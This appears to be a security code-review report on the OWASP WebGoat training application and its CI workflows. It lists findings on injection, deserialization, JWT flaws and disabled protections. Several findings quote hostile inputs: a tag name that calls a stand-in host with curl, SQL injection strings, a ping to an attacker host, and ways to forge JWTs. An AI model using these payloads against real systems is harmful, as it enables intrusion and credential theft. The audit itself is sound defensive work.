
## .github/workflows/build.yml

### [MEDIUM] Missing explicit `permissions` for GITHUB_TOKEN
- **File**: `.github/workflows/build.yml:13`
- **CWE**: CWE-732
- **Evidence**:
```
jobs:
    pre-commit:
        name: Pre-commit check
        runs-on: ubuntu-latest
```
- **Explanation**: The workflow never declares a top-level or job-level `permissions` block, so the `GITHUB_TOKEN` inherits the repository/organization default (often read/write). Any step or action in the workflow (including third-party actions like `pre-commit/action` and `pre-commit-ci/lite-action`) runs with that token, and a compromised or malicious action/dependency in a pull request could read or modify repository contents, releases, or other protected resources. Adding `permissions: contents: read` (or job-scoped equivalents) would enforce least privilege.

### [MEDIUM] Checkout persists credentials by default
- **File**: `.github/workflows/build.yml:19`
- **CWE**: CWE-522
- **Evidence**:
```
-   name: Checkout git repository
    uses: actions/checkout@v7
```
- **Explanation**: `actions/checkout` stores the `GITHUB_TOKEN` in the git config by default (`persist-credentials: true`). Every subsequent step in the job — including third-party actions and any build tooling that shells out to git — can read the token from the local git config. For a `pull_request` workflow that executes untrusted code from forks, this widens the exposure of the token. Setting `persist-credentials: false` (or `persist-credentials: true` only where needed) reduces this risk.

### [MEDIUM] Third-party actions pinned by mutable tag instead of commit SHA
- **File**: `.github/workflows/build.yml:29`
- **CWE**: CWE-829
- **Evidence**:
```
-   name: Pre-commit checks
    uses: pre-commit/action@v3.0.1
-   name: pre-commit-c-lite
    uses: pre-commit-ci/lite-action@v1.2.0
```
- **Explanation**: `pre-commit/action@v3.0.1` and `pre-commit-ci/lite-action@v1.2.0` (and the `actions/checkout@v7` / `actions/setup-python@v7` tags) are referenced by mutable version tags rather than immutable commit SHAs. If a tag is re-pointed or the action's repository is compromised, the workflow will silently execute attacker-controlled code in a `pull_request` context. Pinning to full commit SHAs (with a comment noting the version) prevents this supply-chain substitution.

### [LOW] `pull_request` trigger runs untrusted fork code with default token and no explicit isolation
- **File**: `.github/workflows/build.yml:3`
- **CWE**: CWE-284
- **Evidence**:
```
on:
    pull_request:
        paths-ignore:
            - '.txt'
            - 'LICENSE'
            - 'docs/**'
        branches: [ main ]
```
- **Explanation**: The workflow triggers on `pull_request` targeting `main`, which runs code from forked pull requests. Combined with the missing `permissions` block and default credential persistence, a malicious PR can execute arbitrary steps with whatever token permissions the repository default grants. Using `pull_request_target` is not the fix here (it would be worse), but the workflow should explicitly restrict permissions and avoid persisting credentials so that fork-controlled code has minimal access.

## .github/workflows/release.yml

### [HIGH] Shell command injection via unsanitized `github.ref_name` in `run` steps
- **File**: `.github/workflows/release.yml:25`
- **CWE**: CWE-78
- **Evidence**:
```
- name: "Set labels for ${{ github.ref }}"
  run: |
    echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
    WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
    echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
```
and line 30:
```
mvn --no-transfer-progress versions:set -DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}
```
- **Explanation**: The tag name (`github.ref_name`) is interpolated directly into a shell script. Git tag names may contain characters such as `$`, `(`, `)`, `;`, `&`, backticks, etc. A tag pushed as e.g. `v$(curl evil.example/$(...))` or containing `; malicious-command` would be expanded by the shell at runtime, executing arbitrary commands in the release job. The job runs with `contents: write`, `environment: release`, Docker Hub credentials (`DOCKERHUB_USERNAME`/`DOCKERHUB_TOKEN`), and pushes artifacts/images to Docker Hub and GitHub releases — so injected commands can exfiltrate secrets, publish tampered artifacts, or push to the registry. The same value is also written to `$GITHUB_ENV`, letting an attacker set arbitrary environment variables (e.g. overriding `WEBGOAT_MAVEN_VERSION`) that are later used in the Maven/Docker build steps.

### [MEDIUM] Third-party actions pinned to mutable tags instead of commit SHAs
- **File**: `.github/workflows/release.yml:37`
- **CWE**: CWE-829
- **Evidence**:
```
- uses: softprops/action-gh-release@v3
...
- uses: devops-infra/action-commit-push@v1.5.0
...
- uses: devops-infra/action-pull-request@v1.4.0
```
(also `docker/setup-qemu-action@v4.2.0`, `docker/setup-buildx-action@v4`, `docker/login-action@v4.7.0`, `docker/build-push-action@v7.3.0`, `actions/checkout@v7`)
- **Explanation**: Actions referenced by mutable version tags can be re-pointed by the action maintainer or a compromised account to different code. This workflow holds `contents: write`, Docker Hub credentials, and publishes release artifacts and container images, so a tag-hijack or maintainer compromise would execute attacker-controlled code with release-time secrets and publish tampered artifacts. Pinning to full commit SHAs (with a comment noting the version) would prevent this.

## Dockerfile

_No vulnerabilities found._

## pom.xml

_No vulnerabilities found._

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [CRITICAL] Insecure deserialization triggering arbitrary command execution
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:67`
- **CWE**: CWE-502 (Deserialization of Untrusted Data) / CWE-78 (OS Command Injection)
- **Evidence**:
```
  private void readObject(ObjectInputStream stream) throws Exception {
    // unserialize data so taskName and taskAction are available
    stream.defaultReadObject();
    ...
    if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
        && taskAction.length() < 22) {
      log.info("about to execute: {}", taskAction);
      try {
        Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: Any attacker who can supply a serialized `VulnerableTaskHolder` (e.g., via a deserialization endpoint, session/cache store, or any untrusted serialized stream) causes `readObject` to run. The `taskAction` field is attacker-controlled and is passed to `Runtime.exec()`. The guard only checks that the string starts with "sleep" or "ping" and is shorter than 22 characters, and the freshness check on `requestedExecutionTime` is also attacker-controlled (the attacker sets it to `LocalDateTime.now()` in the serialized payload), so it does not protect anything. An attacker can therefore execute commands such as `ping -c 1 <host>` (SSRF/port scanning) or `sleep`-based delays, and the deserialization path itself is a full untrusted-data deserialization primitive. Impact: remote command execution / SSRF / denial of service triggered simply by deserializing a crafted object.

### [HIGH] Weak/bypassable input validation on command execution
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:63`
- **CWE**: CWE-78 (OS Command Injection)
- **Evidence**:
```
    if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
        && taskAction.length() < 22) {
```
- **Explanation**: The allowlist is a naive prefix check with a length cap. It does not validate arguments, so any string beginning with "sleep" or "ping" under 22 chars is executed, e.g. `ping -c 1 attacker.example` (SSRF/network probing) or `sleep 30` (resource exhaustion). Combined with the deserialization trigger, this is a concrete command-execution weakness rather than a safe allowlist.

### [MEDIUM] Deserialization-time side effects with no integrity/authentication check
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:46`
- **CWE**: CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```
  private void readObject(ObjectInputStream stream) throws Exception {
    // unserialize data so taskName and taskAction are available
    stream.defaultReadObject();
```
- **Explanation**: `readObject` performs side effects (logging, process execution) directly during deserialization with no signature, checksum, or authentication of the serialized payload. Any untrusted serialized object reaching this class executes attacker-chosen actions at deserialization time, before any application-level validation can occur.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [HIGH] CSRF protection disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352
- **Evidence**:
```
.csrf(csrf -> csrf.disable())
```
- **Explanation**: Disabling CSRF protection means any state-changing request (e.g., POST /mail, form logins, admin actions) can be triggered cross-site by an attacker using the victim's authenticated session. Combined with the public POST /mail endpoint and form login, this enables cross-site request forgery against authenticated users.

### [HIGH] Security headers disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693
- **Evidence**:
```
.headers(headers -> headers.disable())
```
- **Explanation**: Disabling Spring Security's default headers removes X-Content-Type-Options, X-Frame-Options/frame-ancestors, Strict-Transport-Security, Referrer-Policy, etc. This exposes the app to clickjacking, MIME-sniffing attacks, and downgrade/information-leakage issues.

### [HIGH] Plaintext password encoder (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:97`
- **CWE**: CWE-256
- **Evidence**:
```
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: Passwords are stored/compared in plaintext. Anyone with access to the user store (or logs/dumps) can read credentials directly, and authentication provides no protection against credential compromise.

### [MEDIUM] Actuator endpoints exposed publicly
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-284
- **Evidence**:
```
"/actuator/**")
    .permitAll()
```
- **Explanation**: All Spring Actuator endpoints (health, env, beans, mappings, heapdump, etc.) are reachable without authentication. Depending on what is exposed, this leaks application configuration, environment variables, internal routes, and potentially sensitive runtime data.

### [MEDIUM] Public POST /mail endpoint
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:50`
- **CWE**: CWE-284
- **Evidence**:
```
.requestMatchers(HttpMethod.POST, "/mail")
.permitAll()
```
- **Explanation**: Any unauthenticated client can POST to /mail, allowing unauthenticated mail delivery/injection into the mailbox. While GET /mail is restricted, the unauthenticated write path can be abused to spam or inject content into mailboxes, and combined with CSRF disabled, can be triggered cross-site.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [HIGH] Unauthenticated destructive endpoint deletes all mailbox data
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67`
- **CWE**: CWE-862 (Missing Authorization)
- **Evidence**:
```
  @DeleteMapping("/mail")
  @ResponseStatus(HttpStatus.ACCEPTED)
  public void deleteAllMail() {
    mailboxRepository.deleteAll();
  }
```
- **Explanation**: The `DELETE /mail` endpoint performs `mailboxRepository.deleteAll()` with no authentication or authorization check and no ownership scoping. Any unauthenticated caller can wipe the entire mailbox (all users' emails) with a single request, causing total data loss and denial of service for the mailbox feature.

### [MEDIUM] Unauthenticated arbitrary email creation with no validation
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58`
- **CWE**: CWE-862 (Missing Authorization) / CWE-915 (Improperly Controlled Modification of Dynamically-Determined Object Attributes)
- **Evidence**:
```
  @PostMapping("/mail")
  @ResponseStatus(HttpStatus.CREATED)
  public void sendEmail(@RequestBody Email email) {
    // time is @JsonIgnore (server-controlled). Stamp the receipt time here: Spring Boot 4 / Jackson
    // 3 deserializes via the all-args constructor, which bypasses the field's default initializer.
    email.setTime(LocalDateTime.now());
    mailboxRepository.save(email);
  }
```
- **Explanation**: Any caller can POST an arbitrary `Email` object (recipient, subject, body, read flag, etc.) and have it persisted without authentication, authorization, or validation. An attacker can inject forged emails into any user's mailbox (e.g., spoofing a trusted sender), spam other users, or pollute the mailbox used by lessons. The server only controls `time`; all other fields are attacker-controlled.

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [HIGH] SQL injection via unsanitized username in CREATE SCHEMA statement
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```java
private void createLessonsForUser(WebGoatUser webGoatUser) {
  jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
  flywayLessons.apply(webGoatUser.getUsername()).migrate();
}
```
- **Explanation**: The username is concatenated directly into a raw SQL statement. Since `addUser(username, password)` accepts a caller-supplied username and passes it to `createLessonsForUser`, an attacker who can register/create a user (or trigger this path) can supply a username containing a double-quote and arbitrary SQL (e.g. `x"; DROP SCHEMA ...; --`), breaking out of the quoted identifier and executing additional statements through `jdbcTemplate.execute`. This can lead to unauthorized schema creation/deletion or other database-level actions, and the same unsanitized username is also used to derive the Flyway schema name, compounding the risk. The username should be validated against a strict allowlist (e.g. `[A-Za-z0-9_]+`) or the schema name should be parameterized/validated before use.

Note: the plaintext password storage (`NoOpPasswordEncoder`) is an intentional design choice of WebGoat (an intentionally vulnerable training app), so it is not reported as a defect here.

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [HIGH] Authentication bypass via missing-parameter acceptance in verifyAccount
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57`
- **CWE**: CWE-287 (Improper Authentication) / CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```
  public boolean verifyAccount(Integer userId, HashMap<String, String> submittedQuestions) {
    // short circuit if no questions are submitted
    if (submittedQuestions.entrySet().size() != secQuestionStore.get(verifyUserId).size()) {
      return false;
    }

    if (submittedQuestions.containsKey("secQuestion0")
        && !submittedQuestions
            .get("secQuestion0")
            .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
      return false;
    }

    if (submittedQuestions.containsKey("secQuestion1")
        && !submittedQuestions
            .get("secQuestion1")
            .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
      return false;
    }

    // else
    return true;
  }
```
- **Explanation**: The checks only reject a submitted answer when the key is present and wrong; they never require the keys to be present. An attacker can submit a map with the correct size (2 entries) that omits `secQuestion1` entirely and substitutes an arbitrary key (e.g. `{"secQuestion0": "Dr. Watson", "secQuestion2": "x"}`). The size check passes, the `secQuestion0` check passes, the `secQuestion1` check is skipped because the key is absent, and the method returns `true` — granting account verification without answering the second security question. Additionally, the `userId` parameter is never used; verification always runs against the hardcoded `verifyUserId` (1223445), so any user is verified against the same stored answers regardless of who is being verified. (Note: this file is part of the OWASP WebGoat deliberately-vulnerable training lessons, so the flaw is intentional for teaching; it should not be used as-is in production.)

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [SEVERITY] HIGH SQL injection via string concatenation in login query
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:45`
- **CWE**: CWE-89
- **Evidence**:
```
        PreparedStatement statement =
            connection.prepareStatement(
                "select password from challenge_users where userid = '"
                    + username_login
                    + "' and password = '"
                    + password_login
                    + "'");
```
- **Explanation**: The `password_login` request parameter is concatenated directly into the SQL string (and `username_login` is concatenated too, though it is constrained to "Larry"). An attacker can supply a crafted password such as `' OR '1'='1` to alter the query logic and bypass the credential check, or use the injection to extract data from the `challenge_users` table. The `PreparedStatement` is used only as a wrapper; no parameter binding is performed, so it provides no protection. Note this is the intentionally vulnerable challenge in WebGoat, but as written it is a genuine injection flaw.

_Note: This file is part of WebGoat, a deliberately vulnerable training application, so the flaw is by design for the challenge._

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java

### [HIGH] RSA generated with small Fermat-prime public exponent
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:42`
- **CWE**: CWE-327 (Use of a Broken or Risky Cryptographic Algorithm)
- **Evidence**:
```
      RSAKeyGenParameterSpec kpgSpec =
          new RSAKeyGenParameterSpec(
              2048, FERMAT_PRIMES[new SecureRandom().nextInt(FERMAT_PRIMES.length)]);
```
- **Explanation**: The public exponent is randomly chosen from {3, 5, 17, 257, 65537}. Exponents 3, 5, and 17 are far below the conventional 65537 and are vulnerable to known low-exponent RSA attacks (e.g., Hastad's broadcast attack when the same key encrypts/signs related messages, and Wiener's continued-fraction attack against small exponents). An attacker who can observe signatures/ciphertexts produced under such a key can recover the private key or forge signatures, defeating the purpose of the RSA signature scheme. The exponent should be fixed to 65537 (or another large, standard value).

### [MEDIUM] Signature verification result not bound to the intended modulus check
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:124`
- **CWE**: CWE-347 (Improper Verification of Cryptographic Signature)
- **Evidence**:
```
        if (modulus.length() == 512) {
          modulus = "00".concat(modulus);
        }
```
- **Explanation**: The leading-zero normalization is applied only when the submitted modulus is exactly 512 hex characters, but `RSAPublicKey.getModulus().toByteArray()` drops leading zero bytes, so a 2048-bit modulus whose top byte is zero yields a 510-character hex string. The normalization therefore does not reliably align the submitted modulus with the key's modulus, making the modulus-equality check unreliable and inconsistent (it can reject valid moduli and, depending on the exact byte-length of the key, fail to normalize the case it was written for). The check should normalize by comparing `new BigInteger(1, hexToBytes(modulus))` against `rsaPubKey.getModulus()` instead of string-length heuristics.

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

This file is part of WebGoat, an intentionally vulnerable training application. The weaknesses visible here (MD5 hashing, weak/predictable secret selection, storing secrets in session) are the deliberate lesson content for the "cryptography/hashing" exercise, not unintended defects. There is also one functional bug (the SHA-256 endpoint reads session attribute `"sha256"` but stores `"sha256Hash"`), which is a correctness issue, not a security flaw.

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

### [HIGH] Private key exposed to any session via unauthenticated endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java:39`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```
  @RequestMapping(path = "/crypto/signing/getprivate", produces = MediaType.TEXT_HTML_VALUE)
  @ResponseBody
  public String getPrivateKey(HttpServletRequest request)
      throws NoSuchAlgorithmException, InvalidAlgorithmParameterException {

    String privateKey = (String) request.getSession().getAttribute("privateKeyString");
    if (privateKey == null) {
      KeyPair keyPair = CryptoUtil.generateKeyPair();
      privateKey = CryptoUtil.getPrivateKeyInPEM(keyPair);
      request.getSession().setAttribute("privateKeyString", privateKey);
      request.getSession().setAttribute("keyPair", keyPair);
    }
    return privateKey;
  }
```
- **Explanation**: Any client that can reach the endpoint (no authentication or authorization check) receives the PEM-encoded RSA private key for the session's key pair. An attacker who obtains this key can forge signatures that the `/crypto/signing/verify` endpoint will accept, defeating the entire purpose of the signing mechanism. Note: this is the intended behavior of the WebGoat cryptography lesson (it exists to teach private-key exposure), so it is not a defect in a production deployment — but as written, the endpoint hands out a live private key over HTTP with no access control, which is a critical weakness if this code were ever used outside the training environment.

_No other exploitable vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java



## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

### [MEDIUM] Predictable session ID generation
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:30`
- **CWE**: CWE-330 (Use of Insufficiently Random Values) / CWE-338
- **Evidence**:
```
private static long id = new Random().nextLong() & Long.MAX_VALUE;
...
private static final Supplier<String> GENERATE_SESSION_ID =
    () -> ++id + "-" + Instant.now().toEpochMilli();
```
- **Explanation**: Session IDs are built from a single incrementing counter plus a millisecond timestamp, so they are sequential and predictable rather than cryptographically random. An attacker who can observe or guess one session ID (e.g., via the `sessions` queue behavior or by observing issued IDs) can enumerate or forge valid session identifiers and hijack authenticated sessions. Note: this file is part of WebGoat, a deliberately vulnerable training application, so the weakness is intentional for the lesson; it should not be used as-is in any real deployment.

_No other vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [HIGH] Insecure Direct Object Reference (IDOR) — unauthorized profile modification
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:51`
- **CWE**: CWE-639
- **Evidence**:
```java
@PutMapping(path = "/IDOR/profile/{userId}", consumes = "application/json")
@ResponseBody
public AttackResult completed(
    @PathVariable("userId") String userId, @RequestBody UserProfile userSubmittedProfile) {

  String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
  // this is where it starts ... accepting the user submitted ID and assuming it will be the same
  // as the logged in userId and not checking for proper authorization
  ...
  UserProfile currentUserProfile = new UserProfile(userId);
  if (userSubmittedProfile.getUserId() != null
      && !userSubmittedProfile.getUserId().equals(authUserId)) {
    currentUserProfile.setColor(userSubmittedProfile.getColor());
    currentUserProfile.setRole(userSubmittedProfile.getRole());
```
- **Explanation**: The endpoint takes `userId` from the URL path and applies the submitted profile fields (color, role) to that profile without verifying that `userId` belongs to the authenticated user. The only check compares the *body* `userId` against the session's authenticated ID, not the path variable, so an attacker can supply any target `userId` in the path and set that user's role/color. This allows an authenticated user to modify another user's profile (e.g., escalate role), which is the intended lesson behavior of this deliberately vulnerable training application.

Note: this file is part of WebGoat, a deliberately vulnerable training/lesson application, so the flaw is intentional and documented in the code comments. It is reported here as the concrete weakness present in the source, not as a defect to be "fixed" in the training environment.

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

### [HIGH] Insecure Direct Object Reference (IDOR) — no horizontal access control on profile lookup
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:49`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```java
if (userId != null && !userId.equals(authUserId)) {
  // on the right track
  UserProfile requestedProfile = new UserProfile(userId);
  // secure code would ensure there was a horizontal access control check prior to dishing up
  // the requested profile
  if (requestedProfile.getUserId() != null
      && requestedProfile.getUserId().equals("2342388")) {
```
- **Explanation**: The endpoint takes an arbitrary `userId` path variable and returns that user's profile without verifying that the authenticated session user is authorized to view it. Any authenticated user (e.g., "tom") can request `/IDOR/profile/<other-user-id>` and receive another user's profile data. Note: this is the intentional, documented flaw of the WebGoat IDOR lesson (the code comments and `AssignmentHints` confirm it is a deliberate training target), so it is not a defect to fix in the training application itself — but as a plain code review it is a genuine, exploitable horizontal-access-control bypass. In any non-training deployment, the fix is to enforce a server-side authorization check (e.g., compare the requested `userId` against the authenticated user's identity or an explicit permission) before returning the profile.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

### [HIGH] Hardcoded credentials and JWT signing secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:45`
- **CWE**: CWE-798
- **Evidence**:
```
  public static final String PASSWORD = "bm5nhSkxCXZkKRy4";
  private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
```
- **Explanation**: The login password and the HS512 signing key are committed in source. Anyone with access to the repository (or the deployed artifact) can authenticate as Jerry and forge/sign arbitrary JWTs, defeating the entire token-based access control in this endpoint.

### [HIGH] Expired JWT accepted for token refresh
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:124`
- **CWE**: CWE-613
- **Evidence**:
```
      } catch (ExpiredJwtException e) {
        user = (String) e.getClaims().get("user");
        refreshToken = (String) json.get("refresh_token");
      }
```
- **Explanation**: When the access token is expired, the endpoint still extracts the `user` claim from the expired token and, if a valid refresh token is supplied, issues a brand-new access token via `createNewTokens(user)`. Expiry is effectively bypassed: an attacker holding an expired token (and a valid refresh token) can mint fresh tokens indefinitely, defeating the token's lifetime.

### [HIGH] Unsigned (alg=none) JWT accepted by the parser
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:91`
- **CWE**: CWE-347
- **Evidence**:
```
        Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(token.replace("Bearer ", ""));
        ...
        if ("Tom".equals(user)) {
          if ("none".equals(jwt.getHeader().get("alg"))) {
```
- **Explanation**: The parser is configured with a signing key but the code explicitly handles and rewards tokens whose header `alg` is `none`. An attacker can craft an unsigned JWT with `alg: none` and a `user: Tom` claim; the parser accepts it and the endpoint returns a success result, granting the protected action without any valid signature.

### [MEDIUM] Access token issued with a future `iat`
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:71`
- **CWE**: CWE-613
- **Evidence**:
```
              .setIssuedAt(new Date(System.currentTimeMillis() + TimeUnit.DAYS.toDays(10)))
```
- **Explanation**: The token's issued-at timestamp is set 10 days in the future, so the token is not valid at issuance and the intended validity window is broken/unpredictable. This undermines the token's expiry semantics and can be combined with the refresh flaw above to extend effective token lifetime.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

Note: this file is part of WebGoat, an intentionally vulnerable training application, so the weaknesses below are deliberate lesson material rather than defects in a production system. They are still concrete, exploitable weaknesses present in the code as written.

### [MEDIUM] Hardcoded JWT signing secrets in source code
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34`
- **CWE**: CWE-798
- **Evidence**:
```
  public static final String[] SECRETS = {
    "victory", "business", "available", "shipping", "washington"
  };
```
- **Explanation**: The signing secrets are hardcoded in the source tree and shipped with the application. Anyone with access to the source (or the deployed artifact) can read the secret list, brute-force the five candidates, and forge valid HS256 tokens for any claims (e.g., `username=WebGoat`), bypassing the `/JWT/secret` check entirely.

### [LOW] Weak pseudo-random selection of the signing secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:37`
- **CWE**: CWE-338
- **Evidence**:
```
  public static final String JWT_SECRET =
      TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: `java.util.Random` is a predictable PRNG, and the secret is drawn from a tiny 5-value set. An attacker who can observe or predict the PRNG state (or simply try all five candidates) can determine the active secret and forge tokens.

### [LOW] Claim validation checks presence only, not values
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:65`
- **CWE**: CWE-345
- **Evidence**:
```
        if (!claims.keySet().containsAll(expectedClaims)) {
```
- **Explanation**: The endpoint only verifies that the expected claim names exist; it never validates claim values (e.g., `iss`, `aud`, `exp`, `sub`). A forged token with the right claim names but arbitrary values is accepted as long as the signature verifies, which is the intended lesson behavior but is a real weakness in any non-training context.

_No other vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [HIGH] Hardcoded JWT signing secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-798
- **Evidence**:
```
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
```
- **Explanation**: The HMAC signing key is a hardcoded, publicly visible constant (`"victory"`). Anyone with access to the source (or the deployed artifact) can forge validly-signed JWTs, including tokens with `admin=true`, bypassing the admin-only `resetVotes` endpoint and the user-validation logic in `getVotes`/`vote`.

### [HIGH] Substring-based user validation
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:111`
- **CWE**: CWE-863
- **Evidence**:
```
if (validUsers.contains(user)) {
```
- **Explanation**: `validUsers` is a plain string `"TomJerrySylvester"`, and `String.contains` performs substring matching. Any substring of that string (e.g. `"Tom"`, `"Jerry"`, `"T"`) is treated as a valid user, so an attacker can log in as a "valid" user without being one. The same flawed check is repeated at lines 144 and 180.

### [MEDIUM] JWT issued in the future with no expiration
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:112`
- **CWE**: CWE-613
- **Evidence**:
```
Claims claims = Jwts.claims().setIssuedAt(Date.from(Instant.now().plus(Duration.ofDays(10))));
```
- **Explanation**: The token is issued with an `iat` 10 days in the future and no `exp` claim is set. Tokens never expire, so a stolen or forged token remains valid indefinitely; the future `iat` also indicates the token is not properly time-bounded.

### [LOW] Session cookie set without security flags
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:120`
- **CWE**: CWE-614
- **Evidence**:
```
Cookie cookie = new Cookie("access_token", token);
response.addCookie(cookie);
```
- **Explanation**: The `access_token` cookie is created with no `HttpOnly`, `Secure`, or `SameSite` attributes. It is readable from JavaScript (XSS can exfiltrate it) and is sent over plain HTTP and cross-site requests, increasing exposure of the bearer token.

### [LOW] Unhandled ClassCastException on malformed `user` claim
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:143`
- **CWE**: CWE-703
- **Evidence**:
```
String user = (String) claims.get("user");
```
- **Explanation**: Only `JwtException` is caught. A token with a non-string `user` claim (e.g. a number or object) causes a `ClassCastException`, which is uncaught and results in a 500 error / unhandled exception rather than a clean guest/unauthorized response.

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [HIGH] SQL injection via JWT `kid` header in signing-key lookup
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89
- **Evidence**:
```
final String kid = (String) header.get("kid");
try (var connection = dataSource.getConnection()) {
  ResultSet rs =
      connection
          .createStatement()
          .executeQuery(
              "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The `kid` value from the attacker-controlled JWT header is concatenated directly into a SQL query. An attacker who can submit a crafted JWT can inject arbitrary SQL (e.g., `' OR '1'='1` or UNION-based payloads) to read the `jwt_keys` table, extract signing keys, and forge valid tokens. This defeats the JWT signature-verification mechanism and can lead to full account takeover (e.g., impersonating privileged users such as Tom/Jerry). Note this is the intentional flaw of the WebGoat lesson, but it is a genuine, exploitable injection in the code as written.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [MEDIUM] Hardcoded/logged credential (Base64-encoded password written to logs)
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31`
- **CWE**: CWE-532 (Insertion of Sensitive Information into Log File)
- **Evidence**:
```
  log.info(
      "Password for Admin: {}",
      Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
```
- **Explanation**: The randomly generated Admin password is written to the application log at startup (Base64 is only encoding, not encryption, so anyone with log access can decode it). An attacker who can read the logs (log aggregation systems, log files, log viewers) can recover the Admin credential and authenticate via the `/LogSpoofing/log-bleeding` endpoint. Note this is the intentional design of the WebGoat "Log Bleeding" training lesson; in a real deployment this must not be done — secrets should never be logged, and the password should be stored/handled without being emitted to logs.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

### [MEDIUM] Unsanitized user input reflected in response (potential XSS)
